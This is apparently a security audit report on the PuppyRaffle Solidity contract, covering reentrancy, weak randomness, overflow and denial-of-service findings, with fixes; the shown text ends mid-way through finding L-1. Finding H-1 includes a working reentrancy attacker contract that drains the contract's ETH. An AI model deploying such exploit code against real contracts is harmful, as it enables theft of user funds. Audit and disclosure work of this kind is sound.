---
title: Protocol Audit Report
author: Myth1call
date: May 27, 2026
header-includes:
  - \usepackage{titling}
  - \usepackage{graphicx}
---

\begin{titlepage}
    \centering
    \begin{figure}[h]
        \centering
        \includegraphics[width=0.5\textwidth]{logo.png} 
    \end{figure}
    \vspace*{2cm}
    {\Huge\bfseries Protocol Audit Report\par}
    \vspace{1cm}
    {\Large Version 1.0\par}
    \vspace{2cm}
    {\Large\itshape Myth1call\par}
    \vfill
    {\large \today\par}
\end{titlepage}

\maketitle

<!-- Your report starts here! -->

Prepared by: [Myth1call](https://github.com/Myth1call)

# Table of Contents
- [Table of Contents](#table-of-contents)
- [Protocol Summary](#protocol-summary)
- [Disclaimer](#disclaimer)
- [Risk Classification](#risk-classification)
- [Audit Details](#audit-details)
  - [Scope](#scope)
  - [Roles](#roles)
- [Executive Summary](#executive-summary)
  - [Issues found](#issues-found)
- [Findings](#findings)
- [High](#high)
- [Medium](#medium)
- [Low](#low)
- [Gas](#gas)
- [Informational](#informational)

# Protocol Summary

**PuppyRaffle** is a single-contract raffle protocol on Ethereum that sells tickets for ETH and mints a unique **ERC-721** “puppy” NFT to one winner per round. The contract inherits **OpenZeppelin `ERC721`** (on-chain metadata via `tokenURI`) and **`Ownable`** (owner can update the fee recipient). It is implemented in **Solidity 0.7.6** as `PuppyRaffle.sol` with no external oracles, governance, or third-party integrations beyond OpenZeppelin and a Base64 helper for JSON metadata.

**Economics and timing.** Each entrant pays a fixed **`entranceFee`** (immutable, set at deploy). A round runs from **`raffleStartTime`** for **`raffleDuration`** seconds. After the duration elapses, anyone may call **`selectWinner`** if at least **four** active players remain. The contract collects `players.length × entranceFee`, sends **80%** to the winner as ETH, and accrues **20%** into **`totalFees`** for later withdrawal to **`feeAddress`**. The owner may call **`changeFeeAddress`** to point fees to a new address.

**Player lifecycle.** Users join via **`enterRaffle(address[] newPlayers)`**, paying `entranceFee × newPlayers.length`; duplicate addresses in the active list are rejected. Players may **`refund(uint256 playerIndex)`** to recover their ticket; refunded slots are cleared to `address(0)` but the array is not compacted, so the player list can contain holes. **`getActivePlayerIndex`** helps locate a player’s index off-chain.

**Winner selection and NFT.** **`selectWinner`** picks a winner index from on-chain entropy (`msg.sender`, `block.timestamp`, `block.difficulty`), pays the prize pool, updates **`previousWinner`**, resets **`players`** and **`raffleStartTime`**, and **`_safeMint`**s one token. Rarity (**common** ~70%, **rare** ~25%, **legendary** ~5%) is derived from a second hash and stored in **`tokenIdToRarity`**; image URIs and trait names are fixed per rarity tier. **`withdrawFees`** sends accumulated fees to **`feeAddress`** when the contract balance equals **`totalFees`** (i.e. no active ticket ETH should remain in the contract).

**Intended users and trust model.** Players trust the raffle rules, timing, and payout split; the fee recipient and contract owner are privileged for fee routing and configuration. Randomness and access control are entirely in-contract—there is no Chainlink VRF or similar service in the current design.

**Audit scope.** This review covers the in-scope Solidity under `./src/`, principally **`PuppyRaffle.sol`**, as a self-contained raffle + NFT minter with native ETH flows only.

# Disclaimer

I make all effort to find as many vulnerabilities in the code in the given time period, but holds no responsibilities for the findings provided in this document. A security audit by the team is not an endorsement of the underlying business or product. The audit was time-boxed and the review of the code was solely on the security aspects of the Solidity implementation of the contracts.

# Risk Classification

|            |        | Impact |        |     |
| ---------- | ------ | ------ | ------ | --- |
|            |        | High   | Medium | Low |
|            | High   | H      | H/M    | M   |
| Likelihood | Medium | H/M    | M      | M/L |
|            | Low    | M      | M/L    | L   |

I use the [CodeHawks](https://docs.codehawks.com/hawks-auditors/how-to-evaluate-a-finding-severity) severity matrix to determine severity. See the documentation for more details.

# Audit Details 

**The findings described in this document correspond the following commit hash:**

Commit hash:
```
2a47715b30cf11ca82db148704e67652ad679cd8
```

## Scope 

```
./src/
 #-- PuppyRaffle.sol
```

## Roles

- Owner: The user who can change `PuppyRaffle::feeAddress`
- Public users can call enterRaffle, refund, selectWinner, withdrawFees.

# Executive Summary

This audit identified **multiple high- and medium-severity issues** in the `PuppyRaffle` protocol that materially affect security, fairness, and liveness of core raffle flows. The most critical problems are: (1) reentrancy in `refund`, (2) predictable/manipulable winner selection randomness, and (3) overflow risk in fee accounting due to `uint64 totalFees` on Solidity 0.7.6. In addition, the protocol contains medium-severity denial-of-service and accounting issues around duplicate checks, payout assumptions for contract winners, and raffle math that uses `players.length` even when refunded slots are present.

The review also found low/informational weaknesses in API design, event coverage, input validation, and code quality. While several findings are best-practice or observability concerns, together they increase operational risk, complicate monitoring, and make future maintenance more error-prone.

**Conclusion:** `PuppyRaffle` should **not be deployed to production** in its current state. High- and medium-severity findings must be remediated before mainnet use, especially around `refund` reentrancy, randomness design, fee accounting, and winner-selection/payout flow. After fixes, the protocol should be re-tested and re-audited (including regression tests for all remediated findings) prior to deployment.


## Issues found

| Severity      | Count |
|---------------|-------|
| High          | 3     |
| Medium        | 3     |
| Low           | 2     |
| Gas           | 2     |
| Informational | 9     |
| Total         | 19    |

# Findings

## High

### [H-1] Reentrancy attack in `PuppyRaffle::refund` allows to drain raffle balance

**Description:** The `PuppyRaffle::refund` function does not follow CEI (Checks, effects, interactions) and as a result, enables participants to drain the contract balance.

In the `PuppyRaffle::refund` function, we first make an external call to the `msg.sender` address and only after making that external call does update `PuppyRaffle::players` array.

```javascript

    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

        payable(msg.sender).sendValue(entranceFee);
        players[playerIndex] = address(0);

        emit RaffleRefunded(playerAddress);
    }

```
A player who has entered the raffle could have a `fallback/receive` function that calls the `PuppyRaffle::refund` function again and claim another refund. They could continue the cycle till the contract balance is drained.

**Impact:** All fees paid by `PuppyRaffle` contract entrants can be drained

**Proof of Concept:**

1. Four players enter the raffle via the `playersEntered` setup (`4 * entranceFee` ETH in the contract).
2. An attacker deploys `ReentrancyAttacker` and calls `attack{value: entranceFee}()`.
3. The attacker contract enters the raffle, then calls `refund(attackerIndex)`.
4. `sendValue` sends `entranceFee` to the attacker contract and invokes `receive()`, which calls `refund(attackerIndex)` again **before** `players[attackerIndex]` is set to `address(0)`.
5. The loop repeats while `address(puppyRaffle).balance >= entranceFee`, withdrawing more than a single ticket price.

**Proof of Code:**

<details>

<Summary>Exploit contract and test</Summary>

```javascript
contract ReentrancyAttacker {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee;
    uint256 attackerIndex;

    constructor(PuppyRaffle _puppyRaffle) {
        puppyRaffle = _puppyRaffle;
        entranceFee = _puppyRaffle.entranceFee();
    }

    function attack() external payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        attackerIndex = puppyRaffle.getActivePlayerIndex(address(this));
        puppyRaffle.refund(attackerIndex);
    }

    receive() external payable {
        if (address(puppyRaffle).balance >= entranceFee) {
            puppyRaffle.refund(attackerIndex);
        }
    }
}
```

```javascript
function testReentrancyRefund() public playersEntered {
    ReentrancyAttacker attackerContract = new ReentrancyAttacker(puppyRaffle);
    uint256 poolBefore = address(puppyRaffle).balance;
    attackerContract.attack{value: entranceFee}();
    assertGt(address(attackerContract).balance, entranceFee);
    assertLt(address(puppyRaffle).balance, poolBefore);
}
```

Run: `forge test --match-test testReentrancyRefund -vvv`

</details>

**Recommended Mitigation:** Follow **Checks-Effects-Interactions (CEI)**: update state and emit events **before** any ETH transfer.

```diff
    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

+       players[playerIndex] = address(0);
+       emit RaffleRefunded(playerAddress);

        payable(msg.sender).sendValue(entranceFee);
-
-       players[playerIndex] = address(0);
-       emit RaffleRefunded(playerAddress);
    }
```

Additional hardening (optional):

- Use OpenZeppelin `ReentrancyGuard` on `refund`, `selectWinner`, and `withdrawFees`.
- Prefer `call` with success check over `sendValue` for consistency with the rest of the contract.

#### Likelihood & Impact:
**IMPACT:** HIGH  
**LIKELIHOOD:** HIGH
**SEVERITY:** HIGH

### [H-2] Weak randomness in `PuppyRaffle::selectWinner` allows users to influence or predict the winner and the rarity of the winning puppy

**Description:** `selectWinner` derives randomness from **public, manipulable on-chain data** instead of a secure RNG (for example Chainlink VRF).

Winner index:

```javascript
uint256 winnerIndex =
    uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
```

Rarity (same caller, overlapping inputs):

```javascript
uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
```

Problems:

1. **`msg.sender`** — whoever **calls** `selectWinner()` is part of the seed. An attacker can simulate the hash off-chain and **choose when to call** (which block / timestamp) or **which account** calls, to bias `winnerIndex` toward their slot in `players`.
2. **`block.timestamp`** — known at transaction time; validators can adjust it within allowed bounds (~15 seconds), influencing the result.
3. **`block.difficulty`** — predictable for a given block; on post-merge Ethereum this field is deprecated in favor of `prevrandao`, but it is still not a private random oracle.
4. **Fully knowable before execution** — anyone who sees the pending `selectWinner` transaction and the current `players` array can compute `winnerIndex` **before** the tx is mined.
5. **Refund front-running** — if a user simulates the draw and sees they will not win, they can **`refund`** in the same block (higher priority fee) to exit before the draw transaction succeeds, avoiding a loss while honest users stay in the pool.

There is no external entropy that a single user cannot model or influence.

**Impact:**

- **Unfair raffle:** A motivated attacker can increase their chance of winning the **prize pool** (~80% of pooled `entranceFee`).
- **Rarity griefing / farming:** The same weak seed controls **legendary vs common** NFT metadata, so the caller can also bias toward desirable `tokenIdToRarity` outcomes.
- **Economic harm to honest players:** Combined with mempool visibility and `refund`, sophisticated users can “play only when they win” in simulation, undermining the intended game fairness.

**Proof of Concept:**

1. Deploy `PuppyRaffle` and run `playersEntered` (four players in `players[0..3]`).
2. Warp time so the raffle ended (`vm.warp(block.timestamp + duration + 1)`).
3. Off-chain (or in a test), compute  
   `winnerIndex = uint256(keccak256(abi.encodePacked(caller, block.timestamp, block.difficulty))) % players.length`  
   using the **same** `caller`, `timestamp`, and `difficulty` as the upcoming `selectWinner` call.
4. If `players[winnerIndex] != caller`, the caller can **`refund`** instead of calling `selectWinner`, or wait and call `selectWinner` from another account / block until simulation shows they win.
5. When `players[winnerIndex] == caller`, call `selectWinner()` — caller receives the prize and a puppy whose **rarity** is also derived from `msg.sender` and `block.difficulty`.

**Recommended Mitigation:**

Use a **verifiable, external** randomness source and remove caller-controlled entropy from the draw.

1. **Chainlink VRF (recommended for production):** Request random words in one transaction, fulfill in a callback, then set `winnerIndex` and `rarity` from the verified random word in the callback (with `nonReentrant` and strict CEI).
2. **Commit–reveal:** Players submit `commitHash` during the raffle; after close, reveal secrets; derive winner from combined reveals (mitigates single-block bias; still needs careful design).
3. **Minimum fixes if upgrading Solidity / chain:** Do not use `msg.sender` in the seed; use `block.prevrandao` (or VRF) plus a future block hash **after** entries close, documented in NatSpec.

#### Likelihood & Impact:
**IMPACT:** HIGH  
**LIKELIHOOD:** MEDIUM
**SEVERITY:** HIGH

### [H-3] Integer overflow of `PuppyRaffle::totalFees` value that loses fees

**Description:** `PuppyRaffle` uses `pragma solidity ^0.7.6` (pre–0.8.0), where integer arithmetic **wraps on overflow** instead of reverting. `totalFees` is a **`uint64`** accumulator updated on every `selectWinner`:

```javascript
totalFees = totalFees + uint64(fee);
```

`uint64` max = `18_446_744_073_709_551_615` wei. Each draw with four players at `entranceFee = 1 ether` adds `fee = 20% × 4 ETH = 0.8 ETH` to `totalFees`. After enough rounds, `totalFees + fee` overflows and **wraps to a small number**, while the contract can still hold **more ETH** than `totalFees` records.

Solidity 0.7.x overflow example:

```javascript
uint64 max = type(uint64).max; // 18446744073709551615
uint64 wrapped = max + 1;      // 0 (wrap-around)
```

`withdrawFees` requires `address(this).balance == uint256(totalFees)`, so incorrect `totalFees` after overflow can **block withdrawals** or mis-account fees owed to `feeAddress`.

**Impact:**

- **Lost / stuck protocol fees:** `feeAddress` cannot withdraw the true cumulative fees once accounting wraps.
- **Broken invariant:** On-chain balance no longer matches `totalFees`, so `withdrawFees` reverts with `"There are currently players active!"` even when only fees remain.
- **Trust / ops risk:** Long-running raffles (or large `entranceFee`) hit the limit sooner; fee theft is not the issue — **fee loss and denial of withdrawal** is.

**Proof of Concept:**

1. Run many raffles until `totalFees` is near `type(uint64).max` (~23+ draws at `0.8 ETH` fee per draw with four players at `1 ETH` entry), **or** set `totalFees` to `type(uint64).max` via storage in a test (see Proof of Code).
2. Call `selectWinner` again so `totalFees = totalFees + uint64(fee)` overflows.
3. Observe `totalFees` drops to a **small** wrapped value, not `max + fee`.
4. Try `withdrawFees`: `address(this).balance != uint256(totalFees)` → revert, so fees are not recoverable through the intended path.

**Proof of Code:**

<details>

<Summary>`testTotalFeesOverflow` in `PuppyRaffleTest.t.sol`</Summary>

```javascript
function testTotalFeesOverflow() public playersEntered {
    // totalFees is packed in slot 15 (offset 20) with feeAddress
    uint256 slotIndex = 15;
    uint256 packed = uint256(uint160(feeAddress)) | (uint256(type(uint64).max) << 160);
    vm.store(address(puppyRaffle), bytes32(slotIndex), bytes32(packed));

    assertEq(puppyRaffle.totalFees(), type(uint64).max);

    uint256 feeThisRound = (4 * entranceFee * 20) / 100;

    vm.warp(block.timestamp + duration + 1);
    vm.roll(block.number + 1);
    puppyRaffle.selectWinner();

    uint64 expectedWrapped = uint64(uint256(type(uint64).max) + feeThisRound);
    assertEq(puppyRaffle.totalFees(), expectedWrapped);
    assertLt(puppyRaffle.totalFees(), 1 ether);
}
```

Run: `forge test --match-test testTotalFeesOverflow -vvv`

</details>

**Recommended Mitigation:**

1. **Upgrade to Solidity >= 0.8.0** so arithmetic overflows revert by default.
2. **Use `uint256` for `totalFees`** (remove narrow cast):

```diff
-   uint64 public totalFees = 0;
+   uint256 public totalFees = 0;

    function selectWinner() external {
        // ...
-       totalFees = totalFees + uint64(fee);
+       totalFees = totalFees + fee;
    }
```

#### Likelihood & Impact:
**IMPACT:** HIGH  
**LIKELIHOOD:** LOW
**SEVERITY:** MEDIUM

## Medium

### [M-1] Looping through players array to check for duplicates in `PuppyRaffle::enterRaffle` function has a potential denial of service attack, incrementing gas costs for future entrants

**Description:** The `PuppyRaffle::enterRaffle` function loops through the `PuppyRaffle::players` array to check for duplicates. However, the longer the `PuppyRaffle::players` array, the more gas cost for this check.
<details>

<Summary>Code in the PuppyRaffle contract</Summary>

```javascript
// @audit DoS attack
@>      for (uint256 i = 0; i < players.length - 1; i++) {
            for (uint256 j = i + 1; j < players.length; j++) {
                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
            }
        }
```

</details>

**Impact:** The gas cost for raffle entrants will greatly increase as more players enter the raffle. Discouraging later users from entering, and causing a rush at the start of the raffle to be one of the first entrants in the queue.

An attacker might make the `PuppyRaffle::players` so big, that no one else can enter the raffle.

**Proof of Concept:**

If we have 2 sets of 100 players enter, the gas costs will grow as such:

- 1st 100 players ~6503224 gas
- 2nd 100 players ~18995464 gas

This is more than 3x more expensive for 2nd 100 players to enter the raffle than for the 1st 100 players.

<details>

<Summary>Code in the test file to prove the possibility of DoS attack</Summary>

```javascript
    function testDenialOfService() public {
        vm.txGasPrice(1);
        uint256 playersLength=100;
        
        address[] memory players = new address[](playersLength);
        for (uint256 i=0; i<playersLength; i++) {
            players[i] = address(i);
        }
        uint256 gasStart=gasleft();
        puppyRaffle.enterRaffle{value: entranceFee*playersLength}(players);
        uint256 gasUsed = (gasStart - gasleft())*tx.gasprice;
        console2.log("Gas used:", gasUsed);

        address[] memory playersSecond = new address[](playersLength);
        for (uint256 i=0; i<playersLength; i++) {
            playersSecond[i] = address(i+playersLength);
        }
        uint256 gasStartSecond=gasleft();
        puppyRaffle.enterRaffle{value: entranceFee*playersLength}(playersSecond);
        uint256 gasUsedSecond = (gasStartSecond - gasleft())*tx.gasprice;
        console2.log("Gas used second:", gasUsedSecond);
    }
```

</details>

**Recommended Mitigation:** There are a few recommendations:

1. Consider allowing duplicates. Users can make new wallet addresses anyways, so a duplicate check doesn't prevent the same person from entering multiple times, only the same wallet.
2. Consider using a mapping to check duplicates. This would allow constant time lookup of whether a user has already entered.

```diff

+   mapping(address => uint256) public addressToRaffleId;
+   uint256 public raffleId = 1;
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
        for (uint256 i = 0; i < newPlayers.length; i++) {
+           require(addressToRaffleId[newPlayers[i]] != raffleId, "PuppyRaffle: Player already entered");
            players.push(newPlayers[i]);
+           addressToRaffleId[newPlayers[i]] = raffleId;
        }
-        // Check for duplicates
-        for (uint256 i = 0; i < players.length - 1; i++) {
-            for (uint256 j = i + 1; j < players.length; j++) {
-                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
-            }
-        }
        emit RaffleEnter(newPlayers);
    }

    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");
+       addressToRaffleId[msg.sender] = 0;
        payable(msg.sender).sendValue(entranceFee);

        players[playerIndex] = address(0);
        emit RaffleRefunded(playerAddress);
    }

    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");

        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
        totalFees = totalFees + uint64(fee);

        uint256 tokenId = totalSupply();

        // We use a different RNG calculation from the winnerIndex to determine rarity
        uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;


        if (rarity <= COMMON_RARITY) {
            tokenIdToRarity[tokenId] = COMMON_RARITY;
        } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
            tokenIdToRarity[tokenId] = RARE_RARITY;
        } else {
            tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
        }

        delete players;
+       raffleId++;
        raffleStartTime = block.timestamp;
        previousWinner = winner;
        (bool success,) = winner.call{value: prizePool}("");
        require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
    }
```

#### Likelihood & Impact:
**IMPACT:** MEDIUM
**LIKELIHOOD:** MEDIUM
**SEVERITY:** MEDIUM

### [M-2] Raffle winners that are smart contract wallets without `receive` or `fallback` function will block the start of new raffle.

**Description:** `selectWinner` ends the current round by paying the winner and minting the NFT. After updating accounting and clearing `players`, it sends the prize with a low-level `call` and **requires** success:

```javascript
delete players;
raffleStartTime = block.timestamp;
previousWinner = winner;
(bool success,) = winner.call{value: prizePool}("");
require(success, "PuppyRaffle: Failed to send prize pool to winner");
_safeMint(winner, tokenId);
```

If `winner` is a **contract** that:

- has **no** `receive()` or `fallback()` payable, or  
- has a payable hook that **reverts** (e.g. rejects unknown senders),

then `winner.call{value: prizePool}("")` returns `success == false`, the `require` fails, and the **entire transaction reverts**. Because of revert, `delete players` and `raffleStartTime` are **not** persisted — the raffle stays in the “ended but not drawn” state with the same `players` list and pooled ETH.

No one can start the next round until a `selectWinner` call **succeeds**. If the drawn address keeps being a non-payable contract (or the same player remains and keeps winning in simulation), **`selectWinner` is bricked** for that pool until that entrant **refunds** or a future draw picks an address that accepts ETH.

This is a medium **denial of service** on raffle completion: funds remain in the contract but the protocol cannot finish the draw and reset.

**Impact:**

- **Stuck raffle:** Prize pool and player entries locked while `selectWinner` repeatedly reverts.
- **Blocked new rounds:** `raffleStartTime` is only advanced inside a successful `selectWinner`; failed draws leave the same round open indefinitely.
- **Griefing:** A user can enter via a contract that rejects ETH and refuse to refund, forcing others to wait or pay gas on failed `selectWinner` attempts.
- **Legitimate smart wallets:** Some contract wallets (minimal proxies, contracts without payable fallback) cannot win prizes even if they entered fairly.

**Proof of Concept:**

1. Deploy `PuppyRaffle` and have **four** entrants, including one **contract with no `receive` / `fallback`** (or an explicit `receive() external payable { revert(); }`).
2. Wait until `block.timestamp >= raffleStartTime + raffleDuration`.
3. Call `selectWinner()` when the weak RNG selects that contract as `winner` (or keep calling until it does — predictable with [H-2]).
4. Observe the transaction **reverts** with `"PuppyRaffle: Failed to send prize pool to winner"`.
5. Verify `players.length` is still **4**, contract balance still holds all entry fees, and no new raffle period has started.
6. Repeat `selectWinner` — same failure while that address remains the selected winner index; other players cannot complete the protocol flow except via **`refund`** by individual entrants.

**Recommended Mitigation:**

1. **Pull payments (preferred):** Do not send ETH inside `selectWinner`. Store the prize, reset the raffle, mint the NFT; the winner pulls funds in a separate `claimPrize()` call. If their contract rejects ETH, **only `claimPrize` reverts** — the next raffle can already start.

```diff
    // --- state (with other mappings) ---
+   mapping(address => uint256) public pendingPrize;

    // --- events ---
+   event PrizePending(address indexed winner, uint256 amount);
+   event PrizeClaimed(address indexed winner, uint256 amount);

    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");

        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
        totalFees = totalFees + uint64(fee);

        uint256 tokenId = totalSupply();
        uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;

        if (rarity <= COMMON_RARITY) {
            tokenIdToRarity[tokenId] = COMMON_RARITY;
        } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
            tokenIdToRarity[tokenId] = RARE_RARITY;
        } else {
            tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
        }

+       pendingPrize[winner] = prizePool;
+       emit PrizePending(winner, prizePool);

        delete players;
        raffleStartTime = block.timestamp;
        previousWinner = winner;
-       (bool success,) = winner.call{value: prizePool}("");
-       require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
    }

+   /// @notice winner withdraws prize after selectWinner (pull payment)
+   function claimPrize() external {
+       uint256 amount = pendingPrize[msg.sender];
+       require(amount > 0, "PuppyRaffle: No prize to claim");
+
+       pendingPrize[msg.sender] = 0;
+       emit PrizeClaimed(msg.sender, amount);
+
+       (bool success,) = msg.sender.call{value: amount}("");
+       require(success, "PuppyRaffle: Prize transfer failed");
+   }

    function withdrawFees() external {
-       require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
+       require(players.length == 0, "PuppyRaffle: There are currently players active!");
+       require(address(this).balance >= uint256(totalFees), "PuppyRaffle: Insufficient balance for fees");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

**Why this fixes [M-2]:** `selectWinner` no longer depends on the winner accepting ETH. Raffle reset and `_safeMint` always succeed (assuming ERC721 receiver accepts the NFT — separate issue). A contract without `receive` can still win; it must implement `claimPrize` via a wallet that accepts ETH, or forfeit the prize while others play the next round.

2. **Separate payout from reset:** Complete state reset in one function; allow `feeAddress` / owner / winner to `withdrawPrize()` in a follow-up tx.

3. **Pre-check (weaker):** `require(winner.isContract() == false)` excludes many smart wallets — often **not** desirable for inclusivity.

4. **Documentation:** If push payments stay, document that only EOAs or contracts with a payable `receive`/`fallback` may enter.

#### Likelihood & Impact:
**IMPACT:** MEDIUM  
**LIKELIHOOD:** MEDIUM
**SEVERITY:** MEDIUM

### [M-3] `PuppyRaffle::selectWinner` uses `players.length` for winner selection and prize math without excluding refunded (`address(0)`) slots

**Description:** `PuppyRaffle::refund` does not remove entries from `players`; it sets `players[playerIndex] = address(0)` and leaves the array length unchanged. `PuppyRaffle::selectWinner` then treats **every slot** in `players` as a full-paying entrant:

```javascript
require(players.length >= 4, "PuppyRaffle: Need at least 4 players");

uint256 winnerIndex =
    uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
address winner = players[winnerIndex];

uint256 totalAmountCollected = players.length * entranceFee;
uint256 prizePool = (totalAmountCollected * 80) / 100;
uint256 fee = (totalAmountCollected * 20) / 100;
```

Problems:

1. **`players.length >= 4`** — four **array slots** are enough, even if one or more are refunded (`address(0)`). The raffle may have fewer than four addresses still holding ticket value in the contract.

2. **Prize / fee math** — `totalAmountCollected` assumes every slot paid `entranceFee`. After refunds, **on-chain balance is lower** than `players.length * entranceFee`, but `prizePool` and `fee` are computed on the inflated figure.

3. **Winner selection** — `winnerIndex` is taken modulo `players.length`, so the draw can land on a **refunded empty slot** (`winner == address(0)`), overlapping with [I-3] but driven here by **refund holes**, not only malicious `enterRaffle` with zero address.

The protocol never tracks an **active player count** separate from `players.length`.

**Impact:**

- **`selectWinner` revert / stuck round:** After refunds, contract ETH is `activePlayers * entranceFee`, but `prizePool` is computed on `players.length * entranceFee`. `winner.call{value: prizePool}` often **reverts** for insufficient balance. The whole transaction reverts (including `delete players`), so the draw cannot finish — similar UX to [M-2], different root cause.

- **Incorrect minimum entrants:** `players.length >= 4` passes with four **slots** even when fewer than four addresses still hold active tickets.

- **`address(0)` winner:** RNG can select a refunded slot; payout to `address(0)` fails ([I-3]).

- **Fee accounting drift:** `totalFees += uint64(fee)` uses an inflated `fee` for the round relative to ETH still in the contract ([H-3], [L-2]).

**Proof of Concept:**

1. Deploy `PuppyRaffle` with `entranceFee = 1 ether`.
2. Four players enter: contract balance = **4 ETH**, `players.length == 4`.
3. One player calls `refund(playerIndex)`; balance = **3 ETH**, `players.length` still **4**, one slot is `address(0)`.
4. Warp past `raffleStartTime + raffleDuration`.
5. Call `selectWinner()`:
   - `totalAmountCollected = 4 * 1 ether = 4 ether`
   - `prizePool = 3.2 ether`, `fee = 0.8 ether` (accounting assumes 4 ether in the pool)
   - Contract only holds **3 ether** → `winner.call{value: 3.2 ether}` **reverts** (`"Failed to send prize pool to winner"`), entire tx reverts, raffle not completed.
6. Alternate outcome: if `winnerIndex` hits the refunded slot, `winner == address(0)` → payout fails for that reason instead.

**Proof of Code:**

<details>

<Summary>Foundry sketch</Summary>

```javascript
function testSelectWinnerRevertsAfterRefundInflatesPrizePool() public {
    address[] memory four = new address[](4);
    four[0] = playerOne;
    four[1] = playerTwo;
    four[2] = playerThree;
    four[3] = playerFour;
    puppyRaffle.enterRaffle{value: entranceFee * 4}(four);

    uint256 idx = puppyRaffle.getActivePlayerIndex(playerFour);
    vm.prank(playerFour);
    puppyRaffle.refund(idx);

    assertEq(address(puppyRaffle).balance, entranceFee * 3);

    vm.warp(block.timestamp + duration + 1);
    vm.expectRevert("PuppyRaffle: Failed to send prize pool to winner");
    puppyRaffle.selectWinner();
}
```

</details>

**Recommended Mitigation:** track active players:

```diff
+   uint256 public activePlayerCount;

    function enterRaffle(...) public payable {
        ...
+       activePlayerCount += newPlayers.length;
    }

    function refund(uint256 playerIndex) public {
        ...
        players[playerIndex] = address(0);
+       activePlayerCount -= 1;
    }

    function selectWinner() external {
-       require(players.length >= 4, "...");
+       require(activePlayerCount >= 4, "...");
+       uint256 totalAmountCollected = activePlayerCount * entranceFee;
        ...
+       // pick winnerIndex only among indices where players[i] != address(0)
    }
```

#### Likelihood & Impact:
**IMPACT:** MEDIUM  
**LIKELIHOOD:** MEDIUM
**SEVERITY:** MEDIUM

## Low

### [L-1] `PuppyRaffle::getActivePlayerIndex` returns 0 for non-existent players and for players at index 0, causing a player at index 0 to incorrectly think that they have not entered to the raffle.

**Description:** `getActivePlayerIndex` is documented to return the player’s index in `players`, and **0 if they are not active**. In practice it also returns **0** when the player is legitimately at array index **0** (the first entrant).

```javascript
function getActivePlayerIndex(address player) external view returns (uint256) {
    for (uint256 i = 0; i < players.length; i++) {
        if (players[i] == player) {
            return i;
        }
    }
    return 0;  // same value as "found at index 0" and "not found"
}
```

Callers (frontends, scripts, or the exploit contract in [H-1]) cannot distinguish:

- **Found** at index `0` → return `0`
- **Not found** / inactive → return `0`

Any off-chain logic that treats `0` as “not in the raffle” (falsy in JavaScript, or `if (index == 0) revert`) will mis-handle the first player. `refund` uses an explicit `playerIndex` argument, so on-chain refunds still require `msg.sender == players[playerIndex]` — but users or integrators can pick the wrong index when the helper lies about membership.

**Impact:**

- **UX / integration bugs:** The first player may believe they are not registered, or a wallet may call `refund(0)` while targeting the wrong account.
- **Unsafe reliance on return value:** Tools that use only `getActivePlayerIndex` without checking `players(index) == msg.sender` can mis-route refunds or show incorrect state.
- **Low direct fund loss on-chain** because `refund` still checks `msg.sender`, but increased risk of user error and brittle automation.

**Proof of Concept:**

1. Deploy `PuppyRaffle` and have **one** address enter the raffle (for example `playerOne`). That address is stored at **`players[0]`** — the first and only active entrant.
2. Call `getActivePlayerIndex(playerOne)`. The function returns **`0`**. This is **correct**: the player’s index in the array is `0`.
3. Call `getActivePlayerIndex` for an address that **never** entered (for example a random `stranger`). The loop finishes without a match, and the function still returns **`0`**.
4. A frontend or script cannot tell the two cases apart. Example: `if (index === 0) { /* not in raffle */ }` would treat **`playerOne` as not registered**, even though they paid `entranceFee` and occupy slot `0`.
5. If the stranger uses the return value blindly and calls `refund(0)`, they attempt to refund **`players[0]`** (playerOne’s ticket), not their own. On-chain `refund` reverts with `"Only the player can refund"` unless `msg.sender` is `playerOne` — so funds are not stolen, but the **wrong index** is chosen because the view function implied membership when there was none.
